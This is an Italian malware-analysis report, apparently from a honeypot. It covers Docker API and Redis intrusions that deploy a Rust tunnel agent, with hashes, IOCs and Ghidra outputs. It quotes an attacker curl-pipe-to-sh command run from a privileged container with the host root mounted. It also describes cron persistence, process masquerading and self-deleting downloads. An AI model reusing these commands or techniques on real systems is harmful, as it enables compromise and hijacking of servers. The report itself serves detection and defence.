# 25 — Docker API → script `sh-v1.txt` → agente Rust `td` (tunnel/pool)

Catturato il 2026-12-11 dall'origine `149.104.111[.]81`. I binari non sono nel repository.

## Catena
1. `POST /containers/create` con immagine `alpine`, `Privileged: true`, mount `/:/host`, `RestartPolicy: unless-stopped`.
2. Comando: `curl -fsL -m180 hxxps://pub-9156483da38d45109355f96a7ae12cc1[.]r2[.]dev/sh-v1.txt | TD_PROJ=dk812 sh`.
3. Lo script sceglie il binario per `uname -m` (`agent-linux`, `-x86`, `-armv6`, `-armv7`, `-arm64`), con riserva `agent-linux-stable`; scarica con python3, curl, wget o python2 (TLS senza verifica).
4. Copia in `/var/tmp/.td-agent`, avvia con `--bypass`, aggiunge cron `*/2` (riavvia se il processo non c'è) e `@reboot`.
Lo script non usa il mount `/host`: l'accesso all'host è disponibile ma in questo script non viene sfruttato.

## Agente (Rust, non impacchettato; non decompilato)
Indicatori dalle stringhe:
- `bpool-9f3kx2m8v7q1z4c6.txt` sullo stesso bucket `r2[.]dev`;
- `hxxps://td-pool-01.f1push-eino.workers[.]dev/pool` e `888317[.]xyz`;
- variabili `TD_HOST`, `TD_PORT`, `TD_TUNPORT`, `TD_TUNPROTO`, `TD_WSGATE`, `TD_PROJ`; trasporto WSS; porte locali `127.0.0.1:18445` e `:19443`.
Dalle stringhe sembra un nodo di tunnel/proxy che prende l'elenco dei server da un "pool": è un'inferenza, il protocollo non è stato analizzato.

## Campioni
| File | Byte | SHA-256 |
|---|---:|---|
| `docker_agent-linux-armv6` | 1483972 | `139311d8ebe6ba75ae68e7500c0d5769516ec27380fb62e9733a4bf1d3794315` |
| `docker_agent-linux-x86` | 1602100 | `6bed2ead4f9c24b497827e708ee9012cd239ba9a8b11f8a6a12757b76925184d` |
| `docker_sh-v1.txt` | 2194 | `7b9f64927e03e0b72a5dc132c4ade2e9f4fadb9ffd25ad946ef4573959f4f18e` |
| `docker_agent-linux-armv7` | 1425016 | `947550f1e77b42163264e9dc1e4fb8c1276b3c17d331719da1198c9c0892bdc7` |
| `docker_agent-linux` | 1678000 | `a6678c9b8b0cecd48ff53eac3d0bbadfa2468d17131b792cb4b8d8909ff9c9d8` |
| `docker_agent-linux-arm64` | 1387952 | `ed45074a2ebe8e8a227c87951cb3699ef058885554dcd9b566db8554a90afe6a` |

## Rilevamento
Regole YARA in `yara/docker_td_agent.yar`; IOC in `ioc_feeds/`.

## Aggiornamento 2026-12-15: secondo operatore con script `agent.sh`

Il 2026-12-13 17:00 UTC un client Docker API da `94.183.208[.]26` ha fatto scaricare dal container `hxxp://94.183.208[.]26:9000/agent.sh` (con un token nell'URL, non riportato). Lo script è diverso da `sh-v1.txt`: stesso schema (Docker API → script → agente), ma altro server e altro agente.

| File | SHA-256 | Dimensione |
|---|---|---|
| `84386bd86eff2f45_docker_agent.sh` | `84386bd86eff2f456a6fb82fe8194d27ab82c8327d4314ed634d23d97137f4b1` | 3158 B |

Cosa fa lo script (305 righe, `sh` POSIX):
- **controllo di duplicazione:** scorre `/proc/*/comm`; se trova `dbus-kworker` con `94.183.208[.]26:9000` nella riga di comando, esce. L'agente si rinomina `dbus-kworker`;
- sceglie l'architettura da `uname -m` (x86_64, aarch64, armv7/6/5, i686, mips, mipsel; su Windows con MSYS/Cygwin scarica `.exe`) e prova anche architetture alternative;
- scarica `hxxp://94.183.208[.]26:443/a/<arch>` (URL firmato con scadenza `exp` e firma `sig`, non riportati) con `wget`, `curl` o `busybox wget`, in `/tmp`, `/dev/shm`, `/var/tmp`, `$HOME` o la cartella corrente; scarta file sotto 40000 byte;
- avvia l'agente con `--server 94.183.208[.]26:9000,94.183.208[.]26:443 --key <chiave> --ssh-pub "" --install --self-delete` (con `setsid`, `nohup` o direttamente). La chiave di 64 caratteri esadecimali non è riportata.

L'agente non è stato catturato: il sensore ha ricevuto solo lo script. Non è stato contattato il server.

## Decompilazione

Ghidra 11.4.3 (headless, script `script/DecompileFiltered.java`), poi `clean_c.py`: tolti i commenti WARNING di Ghidra e, dove indicato, le funzioni di libreria.

| File in `decompiled/` | Dimensione | Cosa contiene |
|---|---:|---|
| `r2_agent_arm64.c.xz` | 777 KB | esportazione completa Ghidra |
| `r2_agent_arm64.indice_funzioni.tsv` | 154 KB | indirizzo, righe, nome |
| `r2_agent_armv6.c.xz` | 674 KB | esportazione completa Ghidra |
| `r2_agent_armv6.indice_funzioni.tsv` | 73 KB | indirizzo, righe, nome |
| `r2_agent_armv7.c.xz` | 682 KB | esportazione completa Ghidra |
| `r2_agent_armv7.indice_funzioni.tsv` | 73 KB | indirizzo, righe, nome |
| `r2_agent_x64.c.xz` | 873 KB | esportazione completa Ghidra |
| `r2_agent_x64.indice_funzioni.tsv` | 88 KB | indirizzo, righe, nome |
| `r2_agent_x86.c.xz` | 761 KB | esportazione completa Ghidra |
| `r2_agent_x86.indice_funzioni.tsv` | 86 KB | indirizzo, righe, nome |

Agente Rust statico strippato: Ghidra non recupera i nomi, quindi l'esportazione completa (compressa `.c.xz`) include anche la libreria standard di Rust. L'indice elenca indirizzo, righe e nome di ogni funzione.

## Variante via Redis (2026-12-19)

`90b7eb0757307aca_redis_fzrd` (638 B, SHA-256 `90b7eb0757307aca812d1991ff1229672d968d214fe796c687d5672913728047`): due righe di cron inserite tramite Redis. La prima notifica il successo a `94[.]183[.]208[.]26:80/hit` (con IP e porta della vittima, scadenza e firma); la seconda scarica ogni minuto `/agent.sh` (con scadenza e firma) dalle porte 443 e 80 dello stesso server, con `wget`, `curl` o `python3`, e lo esegue. È lo stesso C2 di `agent.sh` già documentato qui: **il gruppo usa ora anche Redis come vettore**.

## Aggiornamento 2026-12-23: due build dell'agente Rust con host del gateway diverso
Analisi solo statica (2026-12-23): nessun campione eseguito, nessun server contattato.

| File | Dimensione | SHA-256 |
|---|---:|---|
| `53e444557dfc498a_redis_5736baae-78e2-42dd-ae9f-9e2e3aef8a68` | 1678192 B | `53e444557dfc498aff8ed4f7d35e37eb18ca3414884b3518269f6d51941f8eef` |
| `f1f015e6e681580f_redis_3aa2f3e6-3e13-4438-ba6f-74c604984737` | 1678192 B | `f1f015e6e681580fd9de4ed430b4201100525270a4ce2eba2e8a971d4d5d62a5` |

Due ELF x86-64 `static-pie` strippati di 1.678.192 B, identici tranne 32 byte: il campo `@@TDHOST@@` (segnaposto riempito dall'attaccante) contiene in una build `206[.]187[.]222[.]163` e nell'altra `td-gw-01[.]f1push-eino[.]workers[.]dev`. Stesso codice dell'agente già descritto (variabili `TD_*`, tunnel, `TDEDGE`, `td-gate.local`). Il dominio è un sottodominio dello stesso account Cloudflare Workers `f1push-eino` del pool `td-pool-01` già noto, quindi con ogni probabilità stesso operatore. Arrivati via Redis (nome file con UUID). Non decompilati.

IOC: `206[.]187[.]222[.]163`, `td-gw-01[.]f1push-eino[.]workers[.]dev`.
